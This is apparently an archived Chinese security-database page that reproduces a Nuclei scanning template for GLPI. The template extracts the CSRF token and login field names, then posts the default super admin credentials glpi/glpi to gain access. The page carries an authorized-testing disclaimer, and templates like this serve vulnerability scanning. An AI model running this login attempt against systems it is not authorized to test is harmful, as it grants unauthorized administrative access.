---
title: 'glpi-default-login: GLPI Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: GLPI Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/glpi/glpi-default-login.yaml
biupoc_url: https://poc.biu.life/ti/2BK0WtNLlkMySJT7EOAiSSB9xtRMv0TfliotUaFnp0LkQJJns5F0bcDpYfElmzTthAjWSjKBpg
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/glpi_default_login/
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/glpi-default-login.yaml
- https://forum.glpi-project.org/viewtopic.php?id=23219
- https://glpi-install.readthedocs.io/en/latest/install/wizard.html
- https://www.tenable.com/plugins/was/113436
- https://forum.glpi-project.org/viewtopic.php?id=27784
- https://rdr-it.com/en/glpi-reset-the-password-of-the-glpi-account/
- https://s4e.io/tools/glpi-default-login-scanner
- https://accesschecker.net/en/brand/glpi
- https://github.com/DiouxX/docker-glpi/issues/22
---

# glpi-default-login: GLPI Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2BK0WtNLlkMySJT7EOAiSSB9xtRMv0TfliotUaFnp0LkQJJns5F0bcDpYfElmzTthAjWSjKBpg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GLPI Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GLPI default login credentials were discovered. GLPI is an ITSM software tool that helps you plan and manage IT changes. This template checks if a default super admin account (glpi/glpi) is enabled.

## PoC

```yaml
id: glpi-default-login

info:
  name: GLPI Default Login
  author: andysvints
  severity: high
  description: GLPI default login credentials were discovered. GLPI is an ITSM software tool that helps you plan and manage IT changes. This template checks if a default super admin account (glpi/glpi) is enabled.
  reference:
    - https://glpi-project.org/
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 2
  tags: glpi,default-login,vuln

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /front/login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}

        {{name}}={{user}}&{{password}}={{pass}}&auth=local&submit=Submit&_glpi_csrf_token={{token}}

    attack: pitchfork
    payloads:
      user:
        - glpi
      pass:
        - glpi

    extractors:
      - type: regex
        name: token
        part: body
        internal: true
        group: 1
        regex:
          - "hidden\" name=\"_glpi_csrf_token\" value=\"([0-9a-z]+)\""

      - type: regex
        name: name
        part: body
        internal: true
        group: 1
        regex:
          - "type=\"text\" name=\"([0-9a-z]+)\" id=\"login_name\" required=\"required\""

      - type: regex
        name: password
        part: body
        internal: true
        group: 1
        regex:
          - "type=\"password\" name=\"([0-9a-z]+)\" id=\"login_password\" required=\"required\""

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '<title>GLPI - Standard Interface</title>'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201558489c6cf1b97723bdaf8bd837817f6fef433570cfdd5f0316c91d1fe8bf89022100864342826cbcf2ab960b4a67135d79636296579a501dcd3dba9f53d762ae2909:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_glpi-default-login-glpi-default-login.yaml`](../../pocs/2025/2025_glpi-default-login-glpi-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/glpi/glpi-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/glpi_default_login/
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/glpi-default-login.yaml
- https://forum.glpi-project.org/viewtopic.php?id=23219
- https://glpi-install.readthedocs.io/en/latest/install/wizard.html
- https://www.tenable.com/plugins/was/113436
- https://forum.glpi-project.org/viewtopic.php?id=27784
- https://rdr-it.com/en/glpi-reset-the-password-of-the-glpi-account/
- https://s4e.io/tools/glpi-default-login-scanner
- https://accesschecker.net/en/brand/glpi
- https://github.com/DiouxX/docker-glpi/issues/22
